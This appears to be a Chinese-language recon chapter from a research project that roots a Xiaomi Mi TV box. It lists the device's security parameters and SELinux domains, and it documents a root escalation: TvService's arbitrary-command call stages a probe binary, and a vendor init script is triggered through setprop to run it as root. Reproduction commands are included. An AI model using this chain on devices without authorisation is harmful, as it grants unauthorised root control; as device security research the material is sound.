# 01 · 设备、权限模型与攻击面侦察

## 1. 设备与版本（复现时可对照）

```
ro.product.model / 名称 : MiTV-AZFP0 / MDZ-26-AA（S905X3）
Android                 : 9 (API 28)  ro.build.type=user  ro.secure=1
build                   : 2023-05-10
security patch          : 2022-01-01
kernel                  : Linux 4.9.113 armv7l  (gcc 编译 / 无 KASLR)
SELinux                 : Enforcing (boot 时强制)
```

`/proc/cmdline` 片段（复现时核对）：

```
init=/init console=ttyS0,115200 ...
androidboot.hardware=amlogic androidboot.bootloader=U-Boot 2015.01-...
androidboot.selinux=enforcing buildvariant=user ...
```

**没有**：`ro.boot.verifiedbootstate`、`ro.boot.flash.locked`、`ro.oem_unlock_supported`、
`oem_unlock_enabled` —— 这台不是 AOSP 那套 Android Verified Boot 状态机（见 `docs/07-dead-ends.md`）。

## 2. 域 × 能力（侦察结论）

| 身份 | uid | SELinux 域 | caps | 怎么到达 |
|---|---|---|---|---|
| `adb shell` | 2000 | `u:r:shell:s0` | 无 | `adb` 5555（每次开机被 `com.xiaomi.mitv.settings` 设 0，需手动开）|
| `system_app` | 1000 | `u:r:system_app:s0` | 部分 | `service call TvService 3 s16 "<cmd>"`（平台 TvService 的「任意命令」入口）|
| `misysdiagnose` | **0** | `u:r:misysdiagnose:s0` | **CapEff=CapPrm=CapBnd=0x3fffffffff** | `setprop vendor.misysdiagnose.cmd.arguments` + `setprop vendor.misysdiagnose.cmd.code s` → `/init.mitv.rc` 里的 exec 行 |
| `init` | 0 | `u:r:init:s0` | all | pid 1（静态链接，`/init` 只有 1 个 r-xp 段 00008000-0015e000）|

### 2.1 `misysdiagnose` 属性链（关键入口）

`/init.mitv.rc`（vendor 的 init 脚本）里有一行：

```
on property:vendor.misysdiagnose.cmd.code=*
    exec - root root -- /vendor/bin/misysdiagnose -${code} ${arguments}
```

于是（`system_app` 或 `shell` 都能 setprop `vendor.*`）：

```sh
setprop vendor.misysdiagnose.cmd.arguments /data/diagnosis/probe70
setprop vendor.misysdiagnose.cmd.code s
```

→ init 以 **uid 0、`misysdiagnose` 域** 执行 `/vendor/bin/misysdiagnose -s <你的路径>`。
（`s` = shell 语义；该域**不能**直接 exec 放 `/data` 下的二进制：`xiaomi_data_file` 无 execute 权限，
所以我们是“让 misysdiagnose 去跑”它支持的参数形态 —— 详见 `exploit/README.md`）

### 2.2 `TvService 3`（system_app 的“任意命令”）

```
service call TvService 3 s16 "<cmd>"
```

实测可用动作（system_app uid1000）：`cp`（/sdcard ↔ /data）、`chmod 777 /data/diagnosis`、
`rm`、`setprop vendor.*`。它**不能** exec `/data/diagnosis/*`（rc=126）—— 所以“发射”必须走 2.1 的属性链。
我们只用它做「stage」：把 probe 从 `/sdcard` 复制到 `/data/diagnosis/` 并 chmod 777。

## 3. 关键系统参数（init 域读出来的那份）

```
/proc/sys/kernel/panic_on_oops        = 1      ← 一步走错就 panic 重启
/proc/sys/kernel/kptr_restrict        = 2
/proc/sys/kernel/dmesg_restrict       = 0
/proc/sys/kernel/perf_event_paranoid  = 3
/proc/sys/vm/mmap_min_addr            = 32768
/sys/fs/selinux/enforce               = 1
```

（`/proc/kallsyms` 在 shell / system_app / misysdiagnose / init 四域都是 EACCES —— 所以符号只能靠
  静态分析/离线求偏移，见 `docs/02`、`docs/03`。）

## 4. 设备上的可达面（侦察时记一笔）

- `/dev/block/*`（vendor/product/system/data/boot/…；`loop0..7` 7:x brw）
- `/dev/ion`（ION 全链路可用：ALLOC/SHARE/mmap/FREE）
- `/dev/ashmem`（shell 域完全可用）
- `netlink`（`NETLINK_GENERIC` 等；nl80211）
- `/proc/sys/kernel/*`（部分可写，shell 域看具体）
- `dmesg` 可读（`dmesg_restrict=0`）→ `dmesg` 是排障的第一手材料
- `/data/log/1035_apanic_*`（console-ramoops，panic 现场的落盘）

## 5. 权限边界上的“坑”（都会在后面文档出现）

1. **adb 每次开机被关**：`com.xiaomi.mitv.settings` 开机调 `SettingsUtil.setSettingsValue(adb_enabled, 0)`
   （logcat 06:58:04.451）。所以持久化里需要一个 service 循环把它设 1（`lcs_adb.sh`）。
2. **`adb root` 不生效**：`ro.debuggable=1` + `service.adb.root=1` 后 adbd 重启了（新 pid），但
   `/proc/<pid>/status` 的 `Uid:` 仍 2000 → 这颗 MIUI adbd 不按 AOSP 9 逻辑保留 root。
3. **setuid 无效**：`adb shell` 与 zygote app 都带 `PR_SET_NO_NEW_PRIVS`（4.9 的 /proc/pid/status 不显示
   该字段）→ 4755 root 的 `/system/xbin/lcs_su` 仍是 2000/1000。**不能用 setuid 做提权。**
4. **`/data/diagnosis` 重启后权限掉**：`drwxrw-r--`（无 x）→ 每次重启后先用 TvService `chmod 777`。
5. **shell 域的 /proc 读取被 SELinux 限**：`/proc/slabinfo`、`/proc/buddyinfo`、`/dev/kmsg`、
   `/proc/1/maps` 等常被拒 —— 要到 init 域（或 root 后）才能读。
6. **`dmesg` 的 ramoops 文件**：`dmesg-ramoops-0` 可能停留在旧的崩溃（写之前先看 `console-ramoops-0`）。

## 6. 复现用命令（挖到本轮为止）

```sh
adb connect <box>:5555 && adb -s <box>:5555 shell
# 基本身份
id; getenforce; getprop ro.build.version.security_patch; uname -a
# 看一眼包里可以 post 的属性链
getprop | grep -i misysdiagnose
# stage + fire（请先看 scripts/README.md）
sh scripts/fire.sh probe70
```
